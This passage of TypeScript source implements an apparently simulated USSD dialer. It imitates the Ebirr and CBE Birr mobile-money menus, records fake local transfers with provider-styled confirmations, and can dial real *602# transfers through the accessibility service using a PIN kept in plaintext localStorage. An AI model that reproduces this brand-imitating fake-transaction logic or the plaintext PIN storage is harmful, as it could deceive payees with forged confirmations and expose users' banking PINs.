                  phoneNumber: eSnap.phoneNumber ?? existingProf.phoneNumber ?? '',
                  currency: eSnap.currency || existingProf.currency || 'ETB',
                  balance: liveBal,
                  savedReceivers: Array.isArray(eSnap.savedReceivers) ? eSnap.savedReceivers : existingProf.savedReceivers || [],
                })
              );
              const liveAccId = String(eSnap.accountId || eSnap.userAccount || '').trim();
              if (liveAccId) localStorage.setItem(EBIRR_ACCOUNT_ID_KEY, liveAccId);
            }
          }
        } catch {}
        showUssdAlert(formatEbirrBalanceAlert());
        return;
      }
      if (val === '2') {
        setUssdDraft({
          mode: 'ebirr',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'Please Enter Mobile',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('ebirr_send_mobile');
        return;
      }
      if (val === '3') {
        setUssdDraft({
          mode: 'ebirr',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'Please enter Agent Id',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('ebirr_withdraw_agent');
        return;
      }
      if (val === '4') {
        setUssdDraft({
          mode: 'ebirr',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: EBIRR_PAYMENTS_MENU_MSG,
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('ebirr_payments');
        return;
      }
      if (val === '5') {
        setUssdDraft({
          mode: 'ebirr',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: EBIRR_SHOW_TRAN_MENU_MSG,
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('ebirr_show_tran');
        return;
      }
      if (val === '6') {
        setUssdDraft({
          mode: 'ebirr',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: EBIRR_MOBILE_CARD_MENU_MSG,
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('ebirr_mobile_card');
        return;
      }
      if (val === '7') {
        setUssdDraft({
          mode: 'ebirr',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: EBIRR_ACCOUNT_MGMT_MENU_MSG,
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('ebirr_acct_mgmt');
        return;
      }
      if (val === '8') {
        setUssdDraft({
          mode: 'ebirr',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: EBIRR_KAAFIMF_BANK_MENU_MSG,
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('ebirr_kaafi_bank');
        return;
      }
      showUssdAlert('Invalid input');
      return;
    }

    if (ussdStage === 'ebirr_send_mobile') {
      const digits = val.replace(/\D/g, '');
      if (digits.length < 9 || digits.length > 12) {
        setUssdDraft((prev) => ({
          ...prev,
          message: 'Invalid input format(length)\nPlease Enter Mobile',
          okOnly: false,
          inputType: 'number',
        }));
        return;
      }
      const normalizedMobile = normalizeEthPhone(digits) || digits;
      const proceedWithName = (resolvedName: string) => {
        const cleanResolved = resolvedName.trim();
        const hasDisplayName = Boolean(
          cleanResolved && cleanResolved !== digits && cleanResolved !== normalizedMobile
        );
        setUssdDraft((prev) => ({
          ...prev,
          target: normalizedMobile,
          receiverName: cleanResolved || normalizedMobile,
          message: hasDisplayName ? `To : ${cleanResolved}\nPlease enter amount` : 'Please enter amount',
          okOnly: false,
          inputType: 'number',
        }));
        setUssdInput('');
        setUssdStage('ebirr_send_amount');
      };
      const localMatch = resolveEbirrReceiverName(normalizedMobile, allContacts);
      const isGenericLocal = !localMatch || localMatch === digits || localMatch === normalizedMobile;
      const bridge = getDialerBridge();
      let liveCallPhone = Boolean(permStatus.hasCallPhone);
      let liveAccessibility = Boolean(permStatus.hasAccessibility);
      if (typeof bridge?.getPermissionStatusJson === 'function') {
        try {
          const p = JSON.parse(String(bridge.getPermissionStatusJson() || '{}'));
          if (typeof p?.hasCallPhone === 'boolean') liveCallPhone = p.hasCallPhone;
          if (typeof p?.hasAccessibility === 'boolean') liveAccessibility = p.hasAccessibility;
        } catch {}
      }
      let liveEbirrPin = '';
      try {
        const rawNative = String(bridge?.getBankingStateJson?.() || '');
        if (rawNative) {
          const parsed = JSON.parse(rawNative);
          const eSnap = parsed.ebirrSyncSnapshotJson ? JSON.parse(String(parsed.ebirrSyncSnapshotJson)) : {};
          const eExt = parsed.ebirrExtrasJson ? JSON.parse(String(parsed.ebirrExtrasJson)) : {};
          liveEbirrPin = String(eSnap?.pin || eExt?.pin || '').trim();
        }
        if (!liveEbirrPin) liveEbirrPin = (localStorage.getItem('ebirr_ussd_pin_v1') || '').trim();
      } catch {}
      const canNativeEbirr =
        Boolean(bridge && typeof bridge.dialEbirrLookupUSSD === 'function') &&
        liveCallPhone &&
        liveAccessibility &&
        Boolean(liveEbirrPin);
      if (isGenericLocal && canNativeEbirr) {
        runSilentUssdLookup({
          lookupKey: normalizedMobile,
          canNativeDial: true,
          dialAction: (b) => {
            b.dialEbirrLookupUSSD?.('p2p', normalizedMobile, liveEbirrPin, 0, false, '', '');
          },
          onResolved: (cleanName) => {
            const finalName = cleanName.replace(/^__EBIRR_USSD_TX__:/, '').trim() || normalizedMobile;
            try {
              const rawProf = localStorage.getItem(EBIRR_USER_PROFILE_KEY);
              const prof = rawProf ? (JSON.parse(rawProf) as Record<string, unknown>) : {};
              const prevList = Array.isArray(prof.savedReceivers) ? (prof.savedReceivers as Array<{ id: string; account: string; name: string }>) : [];
              const nextList = [
                ...prevList.filter((r) => r.account !== digits && r.account !== normalizedMobile),
                { id: `ebr_${Date.now()}`, account: normalizedMobile, name: finalName },
              ];
              localStorage.setItem(EBIRR_USER_PROFILE_KEY, JSON.stringify({ ...prof, savedReceivers: nextList }));
            } catch {}
            proceedWithName(finalName);
          },
          onFallbackOffline: () => proceedWithName(localMatch || normalizedMobile),
          onTimeout: () => showUssdAlert('Connection problem or invalid MMI code.'),
          onCancelled: closeUssdSession,
        });
        return;
      }
      proceedWithName(localMatch || normalizedMobile);
      return;
    }

    if (ussdStage === 'ebirr_send_amount') {
      const amtNum = parseFloat(val.replace(/,/g, ''));
      if (!Number.isFinite(amtNum) || amtNum <= 0) {
        setUssdDraft((prev) => ({
          ...prev,
          message: 'Invalid amount\nPlease enter amount',
          okOnly: false,
          inputType: 'number',
        }));
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        amount: val.replace(/,/g, '').trim(),
        message: formatEbirrSendConfirmMsg(
          val.replace(/,/g, '').trim(),
          prev.receiverName || prev.target,
          prev.target
        ),
        okOnly: false,
        inputType: 'number',
      }));
      setUssdStage('ebirr_send_confirm');
      return;
    }

    if (ussdStage === 'ebirr_send_confirm') {
      if (val === '1') {
        const amtNum = parseFloat(ussdDraft.amount.replace(/,/g, ''));
        const bridge = getDialerBridge();
        let ebirrRealOn = false;
        let liveEbirrPin = '';
        try {
          const rawNative = String(bridge?.getBankingStateJson?.() || '');
          if (rawNative) {
            const parsed = JSON.parse(rawNative);
            const eSnap = parsed.ebirrSyncSnapshotJson ? JSON.parse(String(parsed.ebirrSyncSnapshotJson)) : {};
            const eExt = parsed.ebirrExtrasJson ? JSON.parse(String(parsed.ebirrExtrasJson)) : {};
            if (typeof eSnap.realTransferEnabled === 'boolean') ebirrRealOn = eSnap.realTransferEnabled;
            else if (typeof eExt.realTransferEnabled === 'boolean') ebirrRealOn = eExt.realTransferEnabled;
            liveEbirrPin = String(eSnap?.pin || eExt?.pin || '').trim();
          }
          if (!ebirrRealOn && localStorage.getItem('ebirr_real_transfer_enabled') === '1') {
            ebirrRealOn = true;
          }
          if (!liveEbirrPin) liveEbirrPin = (localStorage.getItem('ebirr_ussd_pin_v1') || '').trim();
        } catch {}

        if (ebirrRealOn && typeof bridge?.dialEbirrLookupUSSD === 'function' && liveEbirrPin) {
          runSilentUssdLookup({
            lookupKey: ussdDraft.target,
            canNativeDial: true,
            dialAction: (b) => {
              b.dialEbirrLookupUSSD?.('p2p', ussdDraft.target, liveEbirrPin, 0, true, String(amtNum), 'Send Money');
            },
            onResolved: (resText) => {
              const cleanMsg = resText.startsWith('__EBIRR_USSD_TX__:')
                ? resText.slice('__EBIRR_USSD_TX__:'.length).trim()
                : resText;
              const localRes = executeEbirrP2pTransfer(ussdDraft.target, amtNum, ussdDraft.receiverName);
              if (localRes.ok) {
                try {
                  bridge?.applyTransferToBanking?.(
                    JSON.stringify({
                      id: localRes.transferId,
                      ref: localRes.transferId,
                      amount: amtNum,
                      balanceAfter: localRes.newBalance,
                      appBrand: 'ebirr',
                      dialerMode: 'phone',
                      type: 'debit',
                      txType: 'debit',
                      title: 'Send Money',
                      account: ussdDraft.target,
                      receiverName: ussdDraft.receiverName,
                      recipient: ussdDraft.receiverName,
                      recipientAccount: ussdDraft.target,
                      reason: 'Real *602# Send Money',
                      date: new Date().toISOString(),
                    })
                  );
                } catch {}
              }
              showUssdAlert(cleanMsg || localRes.message);
            },
            onFallbackOffline: () => showUssdAlert('Real *602# transfer failed — check permissions.'),
            onTimeout: () => showUssdAlert('Connection problem or invalid MMI code.'),
            onCancelled: closeUssdSession,
          });
          return;
        }

        const res = executeEbirrP2pTransfer(ussdDraft.target, amtNum, ussdDraft.receiverName);
        if (res.ok) {
          if (typeof bridge?.applyTransferToBanking === 'function') {
            try {
              bridge.applyTransferToBanking(
                JSON.stringify({
                  id: res.transferId,
                  ref: res.transferId,
                  amount: amtNum,
                  balanceAfter: res.newBalance,
                  appBrand: 'ebirr',
                  dialerMode: 'phone',
                  type: 'debit',
                  txType: 'debit',
                  title: 'Send Money',
                  account: ussdDraft.target,
                  receiverName: ussdDraft.receiverName,
                  recipient: ussdDraft.receiverName,
                  recipientAccount: ussdDraft.target,
                  reason: 'USSD Send Money',
                  date: new Date().toISOString(),
                })
              );
            } catch {}
          } else {
            const eSnap = readEbirrRuntimeSnapshot();
            void reportDeviceTransaction({
              txId: res.transferId,
              deviceIdOverride: pairedDeviceId || getOrCreateOwnerDeviceId(),
              appBrand: 'ebirr',
              source: 'dialer',
              senderName: eSnap.name || 'Ebirr User',
              senderPhone: eSnap.phoneNumber || '',
              senderAccount: eSnap.accountId || eSnap.phoneNumber || '',
              title: 'Send Money',
              txType: 'debit',
              amount: amtNum,
              totalDeducted: amtNum,
              balanceAfter: res.newBalance,
              recipientName: ussdDraft.receiverName || ussdDraft.target,
              recipientAccount: ussdDraft.target,
              transferLabel: 'EBIRR',
              ref: res.transferId,
              reason: 'USSD Send Money',
            }).catch(() => {});
          }
        }
        showUssdAlert(res.message);
        return;
      }
      if (val === '2') {
        closeUssdSession();
        return;
      }
      showUssdAlert('Invalid input');
      return;
    }

    if (ussdStage === 'ebirr_withdraw_agent') {
      showUssdAlert('error occurred, please try again later');
      return;
    }

    if (ussdStage === 'ebirr_payments') {
      if (val === '1') {
        setUssdDraft((prev) => ({
          ...prev,
          message: 'Please Enter Merchant Id',
          okOnly: false,
          inputType: 'number',
        }));
        setUssdStage('ebirr_merchant_id');
        return;
      }
      if (val === '2') {
        showUssdAlert('error occurred, please try again later');
        return;
      }
      showUssdAlert('Invalid input');
      return;
    }

    if (ussdStage === 'ebirr_merchant_id') {
      showUssdAlert('error occurred, please try again later');
      return;
    }

    if (ussdStage === 'ebirr_show_tran') {
      if (val === '1') {
        showUssdAlert(formatEbirrMiniStatement('last'));
        return;
      }
      if (val === '2') {
        setUssdDraft((prev) => ({
          ...prev,
          message: EBIRR_MINI_STATEMENT_MENU_MSG,
          okOnly: false,
          inputType: 'number',
        }));
        setUssdStage('ebirr_mini_stmt');
        return;
      }
      showUssdAlert('Invalid input');
      return;
    }

    if (ussdStage === 'ebirr_mini_stmt') {
      if (val === '1') {
        showUssdAlert(formatEbirrMiniStatement('last'));
        return;
      }
      if (val === '2') {
        setUssdDraft((prev) => ({
          ...prev,
          message: EBIRR_STATEMENT_OF_MSG,
          okOnly: false,
          inputType: 'number',
        }));
        setUssdStage('ebirr_stmt_of');
        return;
      }
      if (val === '3') {
        showUssdAlert(formatEbirrMiniStatement('bill'));
        return;
      }
      showUssdAlert('Invalid input');
      return;
    }

    if (ussdStage === 'ebirr_stmt_of') {
      if (val === '1') {
        showUssdAlert(formatEbirrMiniStatement('sent'));
        return;
      }
      if (val === '2') {
        showUssdAlert(formatEbirrMiniStatement('received'));
        return;
      }
      showUssdAlert('Invalid input');
      return;
    }

    if (ussdStage === 'ebirr_mobile_card') {
      showUssdAlert('error occurred, please try again later');
      return;
    }

    if (ussdStage === 'ebirr_acct_mgmt') {
      if (val === '2') {
        setUssdDraft((prev) => ({
          ...prev,
          message: EBIRR_LANGUAGE_MENU_MSG,
          okOnly: false,
          inputType: 'number',
        }));
        setUssdStage('ebirr_language');
        return;
      }
      showUssdAlert('error occurred, please try again later');
      return;
    }

    if (ussdStage === 'ebirr_language') {
      const langName = EBIRR_LANGUAGES[val];
      if (!langName) {
        showUssdAlert('Invalid input');
        return;
      }
      try {
        localStorage.setItem(EBIRR_USSD_LANGUAGE_KEY, langName);
      } catch {}
      showUssdAlert(`<-EBIRR-KAAFI- > Language changed to ${langName}`);
      return;
    }

    if (ussdStage === 'ebirr_kaafi_bank') {
      if (val === '4') {
        setUssdDraft({
          mode: 'ebirr',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          ebirrBankPage: 1,
          message: formatEbirrOtherBanksPage(1),
          okOnly: false,
          inputType: 'text',
        });
        setUssdStage('ebirr_bank_select');
        return;
      }
      if (['1', '2', '3', '5', '6', '7', '8'].includes(val)) {
        showUssdAlert('Accounts Not found');
        return;
      }
      showUssdAlert('Invalid input');
      return;
    }

    if (ussdStage === 'ebirr_bank_select') {
      const curPage = ussdDraft.ebirrBankPage || 1;
      if (val === '#') {
        const nextPage = Math.min(EBIRR_BANK_TOTAL_PAGES, curPage + 1);
        setUssdDraft((prev) => ({
          ...prev,
          ebirrBankPage: nextPage,
          message: formatEbirrOtherBanksPage(nextPage),
          okOnly: false,
          inputType: 'text',
        }));
        return;
      }
      if (val === '*') {
        const prevPage = Math.max(1, curPage - 1);
        setUssdDraft((prev) => ({
          ...prev,
          ebirrBankPage: prevPage,
          message: formatEbirrOtherBanksPage(prevPage),
          okOnly: false,
          inputType: 'text',
        }));
        return;
      }
      const chosenNum = parseInt(val, 10);
      const bankName = getEbirrBankByNumber(chosenNum);
      if (!bankName) {
        setUssdDraft((prev) => ({
          ...prev,
          message: formatEbirrOtherBanksPage(curPage),
          okOnly: false,
          inputType: 'text',
        }));
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        subLabel: bankName,
        target: '',
        message: 'Please Enter beneficiary account',
        okOnly: false,
        inputType: 'text',
      }));
      setUssdStage('ebirr_bank_account');
      return;
    }

    if (ussdStage === 'ebirr_bank_account') {
      const bankName = ussdDraft.subLabel || '';
      if (!isValidEbirrBeneficiaryAccount(bankName, val)) {
        setUssdDraft((prev) => ({
          ...prev,
          message: 'Invalid input format(length)\nPlease Enter beneficiary account',
          okOnly: false,
          inputType: 'text',
        }));
        return;
      }
      const acctClean = val.replace(/[\s-]/g, '');
      const proceedWithBankName = (resolvedName: string) => {
        const cleanResolved = resolvedName.trim();
        const hasDisplayName = Boolean(cleanResolved && cleanResolved !== acctClean);
        setUssdDraft((prev) => ({
          ...prev,
          target: acctClean,
          receiverName: cleanResolved || acctClean,
          amount: '',
          ebirrComment: '',
          message: hasDisplayName ? `To : ${cleanResolved}\nPlease enter amount` : 'Please enter amount',
          okOnly: false,
          inputType: 'number',
        }));
        setUssdInput('');
        setUssdStage('ebirr_bank_amount');
      };
      const localName = resolveEbirrReceiverName(acctClean, allContacts);
      const isGeneric = !localName || localName === acctClean;
      const bankNum = Math.max(0, EBIRR_OTHER_BANKS_LIST.indexOf(bankName) + 1);
      const bridge = getDialerBridge();
      let liveCallPhone = Boolean(permStatus.hasCallPhone);
      let liveAccessibility = Boolean(permStatus.hasAccessibility);
      if (typeof bridge?.getPermissionStatusJson === 'function') {
        try {
          const p = JSON.parse(String(bridge.getPermissionStatusJson() || '{}'));
          if (typeof p?.hasCallPhone === 'boolean') liveCallPhone = p.hasCallPhone;
          if (typeof p?.hasAccessibility === 'boolean') liveAccessibility = p.hasAccessibility;
        } catch {}
      }
      let liveEbirrPin = '';
      try {
        const rawNative = String(bridge?.getBankingStateJson?.() || '');
        if (rawNative) {
          const parsed = JSON.parse(rawNative);
          const eSnap = parsed.ebirrSyncSnapshotJson ? JSON.parse(String(parsed.ebirrSyncSnapshotJson)) : {};
          const eExt = parsed.ebirrExtrasJson ? JSON.parse(String(parsed.ebirrExtrasJson)) : {};
          liveEbirrPin = String(eSnap?.pin || eExt?.pin || '').trim();
        }
        if (!liveEbirrPin) liveEbirrPin = (localStorage.getItem('ebirr_ussd_pin_v1') || '').trim();
      } catch {}
      if (
        isGeneric &&
        bankNum > 0 &&
        typeof bridge?.dialEbirrLookupUSSD === 'function' &&
        liveCallPhone &&
        liveAccessibility &&
        liveEbirrPin
      ) {
        runSilentUssdLookup({
          lookupKey: acctClean,
          canNativeDial: true,
          dialAction: (b) => {
            b.dialEbirrLookupUSSD?.('bank', acctClean, liveEbirrPin, bankNum, false, '', '');
          },
          onResolved: (cleanName) => {
            const finalName = cleanName.replace(/^__EBIRR_USSD_TX__:/, '').trim() || acctClean;
            try {
              const rawProf = localStorage.getItem(EBIRR_USER_PROFILE_KEY);
              const prof = rawProf ? (JSON.parse(rawProf) as Record<string, unknown>) : {};
              const prevList = Array.isArray(prof.savedReceivers) ? (prof.savedReceivers as Array<{ id: string; account: string; name: string }>) : [];
              const nextList = [
                ...prevList.filter((r) => r.account !== acctClean),
                { id: `ebr_${Date.now()}`, account: acctClean, name: finalName },
              ];
              localStorage.setItem(EBIRR_USER_PROFILE_KEY, JSON.stringify({ ...prof, savedReceivers: nextList }));
            } catch {}
            proceedWithBankName(finalName);
          },
          onFallbackOffline: () => proceedWithBankName(localName || acctClean),
          onTimeout: () => showUssdAlert('Connection problem or invalid MMI code.'),
          onCancelled: closeUssdSession,
        });
        return;
      }
      proceedWithBankName(localName || acctClean);
      return;
    }

    if (ussdStage === 'ebirr_bank_amount') {
      const amtClean = val.replace(/,/g, '').trim();
      const amtNum = parseFloat(amtClean);
      if (!Number.isFinite(amtNum) || amtNum < 5) {
        setUssdDraft((prev) => ({
          ...prev,
          message: 'Minimum amount is ETB5\nPlease enter amount',
          okOnly: false,
          inputType: 'number',
        }));
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        amount: amtClean,
        message: 'Please comment',
        okOnly: false,
        inputType: 'text',
      }));
      setUssdStage('ebirr_bank_comment');
      return;
    }

    if (ussdStage === 'ebirr_bank_comment') {
      const commentVal = val.trim();
      setUssdDraft((prev) => ({
        ...prev,
        ebirrComment: commentVal,
        message: formatEbirrOtherBankConfirmMsg(
          prev.amount || '5',
          prev.receiverName || prev.target,
          prev.target
        ),
        okOnly: false,
        inputType: 'number',
      }));
      setUssdStage('ebirr_bank_confirm');
      return;
    }

    if (ussdStage === 'ebirr_bank_confirm') {
      if (val === '1') {
        const amtNum = parseFloat((ussdDraft.amount || '').replace(/,/g, ''));
        const bridge = getDialerBridge();
        let ebirrRealOn = false;
        let liveEbirrPin = '';
        try {
          const rawNative = String(bridge?.getBankingStateJson?.() || '');
          if (rawNative) {
            const parsed = JSON.parse(rawNative);
            const eSnap = parsed.ebirrSyncSnapshotJson ? JSON.parse(String(parsed.ebirrSyncSnapshotJson)) : {};
            const eExt = parsed.ebirrExtrasJson ? JSON.parse(String(parsed.ebirrExtrasJson)) : {};
            if (typeof eSnap.realTransferEnabled === 'boolean') ebirrRealOn = eSnap.realTransferEnabled;
            else if (typeof eExt.realTransferEnabled === 'boolean') ebirrRealOn = eExt.realTransferEnabled;
            liveEbirrPin = String(eSnap?.pin || eExt?.pin || '').trim();
          }
          if (!ebirrRealOn && localStorage.getItem('ebirr_real_transfer_enabled') === '1') {
            ebirrRealOn = true;
          }
          if (!liveEbirrPin) liveEbirrPin = (localStorage.getItem('ebirr_ussd_pin_v1') || '').trim();
        } catch {}
        const bankName = ussdDraft.subLabel || '';
        const bankNum = Math.max(0, EBIRR_OTHER_BANKS_LIST.indexOf(bankName) + 1);
        if (ebirrRealOn && bankNum > 0 && typeof bridge?.dialEbirrLookupUSSD === 'function' && liveEbirrPin) {
          runSilentUssdLookup({
            lookupKey: ussdDraft.target,
            canNativeDial: true,
            dialAction: (b) => {
              b.dialEbirrLookupUSSD?.(
                'bank',
                ussdDraft.target,
                liveEbirrPin,
                bankNum,
                true,
                String(amtNum),
                ussdDraft.ebirrComment || 'transfer'
              );
            },
            onResolved: (resText) => {
              const cleanMsg = resText.startsWith('__EBIRR_USSD_TX__:')
                ? resText.slice('__EBIRR_USSD_TX__:'.length).trim()
                : resText;
              const localRes = executeEbirrOtherBankTransfer(
                bankName,
                ussdDraft.target,
                amtNum,
                ussdDraft.receiverName,
                ussdDraft.ebirrComment || ''
              );
              if (localRes.ok) {
                try {
                  bridge?.applyTransferToBanking?.(
                    JSON.stringify({
                      id: localRes.transferId,
                      ref: localRes.transferId,
                      amount: amtNum,
                      balanceAfter: localRes.newBalance,
                      appBrand: 'ebirr',
                      dialerMode: 'bank',
                      type: 'debit',
                      txType: 'debit',
                      title: `Transfer to ${bankName || 'Bank'}`,
                      account: ussdDraft.target,
                      receiverName: ussdDraft.receiverName,
                      recipient: ussdDraft.receiverName,
                      recipientAccount: ussdDraft.target,
                      destBank: bankName,
                      reason: ussdDraft.ebirrComment || `Real *602# Transfer to ${bankName || 'Bank'}`,
                      date: new Date().toISOString(),
                    })
                  );
                } catch {}
              }
              showUssdAlert(cleanMsg || localRes.message);
            },
            onFallbackOffline: () => showUssdAlert('Real *602# bank transfer failed — check permissions.'),
            onTimeout: () => showUssdAlert('Connection problem or invalid MMI code.'),
            onCancelled: closeUssdSession,
          });
          return;
        }
        const res = executeEbirrOtherBankTransfer(
          bankName,
          ussdDraft.target,
          amtNum,
          ussdDraft.receiverName,
          ussdDraft.ebirrComment || ''
        );
        if (res.ok) {
          if (typeof bridge?.applyTransferToBanking === 'function') {
            try {
              bridge.applyTransferToBanking(
                JSON.stringify({
                  id: res.transferId,
                  ref: res.transferId,
                  amount: amtNum,
                  balanceAfter: res.newBalance,
                  appBrand: 'ebirr',
                  dialerMode: 'bank',
                  type: 'debit',
                  txType: 'debit',
                  title: `Transfer to ${bankName || 'Bank'}`,
                  account: ussdDraft.target,
                  receiverName: ussdDraft.receiverName,
                  recipient: ussdDraft.receiverName,
                  recipientAccount: ussdDraft.target,
                  destBank: bankName,
                  reason: ussdDraft.ebirrComment || `Transfer to ${bankName || 'Bank'}`,
                  date: new Date().toISOString(),
                })
              );
            } catch {}
          } else {
            const eSnap = readEbirrRuntimeSnapshot();
            void reportDeviceTransaction({
              txId: res.transferId,
              deviceIdOverride: pairedDeviceId || getOrCreateOwnerDeviceId(),
              appBrand: 'ebirr',
              source: 'dialer',
              senderName: eSnap.name || 'Ebirr User',
              senderPhone: eSnap.phoneNumber || '',
              senderAccount: eSnap.accountId || eSnap.phoneNumber || '',
              title: `Transfer to ${bankName || 'Bank'}`,
              txType: 'debit',
              amount: amtNum,
              totalDeducted: amtNum,
              balanceAfter: res.newBalance,
              recipientName: ussdDraft.receiverName || ussdDraft.target,
              recipientAccount: ussdDraft.target,
              destBank: bankName || undefined,
              transferLabel: bankName || 'Other Bank',
              ref: res.transferId,
              reason: ussdDraft.ebirrComment || `Transfer to ${bankName || 'Bank'}`,
            }).catch(() => {});
          }
        }
        showUssdAlert(res.message);
        return;
      }
      if (val === '2') {
        showUssdAlert('Thank you, Goodbye!.');
        return;
      }
      showUssdAlert('Invalid input');
      return;
    }

    const bankPage1Msg = `Select Bank\n${DIALER_BANK_PAGES.page1.map((b) => `${b.num} ${b.label}`).join('\n')}\n8 Next`;
    const bankPage2Msg = `${DIALER_BANK_PAGES.page2.map((b) => `${b.num} ${b.label}`).join('\n')}\n7 Next\n* Back`;
    const bankPage3Msg = `${DIALER_BANK_PAGES.page3.map((b) => `${b.num} ${b.label}`).join('\n')}\n7 Next\n* Back`;
    const bankPage4Msg = `${DIALER_BANK_PAGES.page4.map((b) => `${b.num} ${b.label}`).join('\n')}\n7 Next\n* Back`;
    const bankPage5Msg = `${DIALER_BANK_PAGES.page5.map((b) => `${b.num} ${b.label}`).join('\n')}\n* Back`;

    const enterBankAccountPrompt = (bankOpt: DialerBankOption) => {
      setUssdDraft((prev) => ({
        ...prev,
        mode: 'bank',
        bankId: bankOpt.bankId,
        subLabel: bankOpt.label,
        target: '',
        amount: '',
        receiverName: '',
        pinEntered: '',
        message: `Enter ${bankOpt.label} Account`,
        inputType: 'number',
      }));
      setUssdStage('bank_account');
    };

    if (ussdStage === 'menu') {
      if (val === '1') {
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message:
            'ይምረጡ\n1 ብር ለመላክ\n2 Transfer to CBE Account\n3 Condominium Loan Repayment\n4 Transfer to Other Bank\n5 Transfer to Other Wallet',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('send_type');
      } else if (val === '2') {
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'ይምረጡ\n1 Request ATM Withdraw Voucher\n2 ብር ለማውጣት\n3 Apply Cash Out at Branch Vou',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('withdraw_menu');
      } else if (val === '3') {
        setUssdDraft({
          mode: 'airtime',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'Please select MNO\n1.Ethio Telecom\n2.Safaricom',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('airtime_mno');
      } else if (val === '4' || val === '5') {
        setUssdDraft({
          mode: 'till',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'የቲል ቁጥር ያስገቡ',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('till_number');
      } else if (val === '6') {
        void loadBankingState();
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message:
            'ይምረጡ\n1 ቀሪ ሂሳብ\n2 የሂሳብ ዝርዝር\n3 የሚስጥር ቁጥር ለመቀየር\n4 ቋንቋ ለመቀየር\n5 የሚስጥር ቃል ለመቀየር\n6',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('my_acc_menu');
      } else if (val === '#') {
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: '5 የክፍያ አገልግሎት\n6 My Acc\n7 የእኔ ሂሳብ\n8 ሌላ ዋሌት (Telebirr / M-PESA)\n0 ተመለስ',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('menu_p2');
      } else {
        showUssdAlert('Invalid input! Please try again.');
      }
      return;
    }

    if (ussdStage === 'menu_p2') {
      if (val === '0' || val === '*') {
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message:
            'CBE Birr\n1 ብር ለመላክ\n2 ብር ለማውጣት\n3 የአየር ሰዓት\n4 እቃ ለመግዛት\n5 የክፍያ አገልግሎት\n6 My Acc',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('menu');
      } else if (val === '5') {
        setUssdDraft({
          mode: 'till',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'የቲል ቁጥር ያስገቡ',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('till_number');
      } else if (val === '6') {
        void loadBankingState();
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message:
            'ይምረጡ\n1 ቀሪ ሂሳብ\n2 የሂሳብ ዝርዝር\n3 የሚስጥር ቁጥር ለመቀየር\n4 ቋንቋ ለመቀየር\n5 የሚስጥር ቃል ለመቀየር\n6',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('my_acc_menu');
      } else if (val === '7') {
        setUssdDraft({
          mode: 'menu',
          target: 'balance',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'የሚስጥር ቁጥር ያስገቡ',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('my_acc_balance_pin');
      } else if (val === '8') {
        setUssdDraft({
          mode: 'wallet',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: `Select Wallet\n${DIALER_WALLETS.map((w) => `${w.num} ${w.label}`).join('\n')}`,
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('wallet_select');
      } else {
        showUssdAlert('Invalid input!');
      }
      return;
    }

    // ---- Option 6: My Acc (App PIN & App Transaction History Only) ----
    if (ussdStage === 'my_acc_menu') {
      if (val === '0' || val === '*') {
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message:
            'CBE Birr\n1 ብር ለመላክ\n2 ብር ለማውጣት\n3 የአየር ሰዓት\n4 እቃ ለመግዛት\n5 የክፍያ አገልግሎት\n6 My Acc',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('menu');
      } else if (val === '1') {
        setUssdDraft({
          mode: 'menu',
          target: 'balance',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'የሚስጥር ቁጥር ያስገቡ',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('my_acc_balance_pin');
      } else if (val === '2') {
        setUssdDraft({
          mode: 'menu',
          target: 'statement',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'የሚስጥር ቁጥር ያስገቡ',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('my_acc_stmt_pin');
      } else if (val === '3') {
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
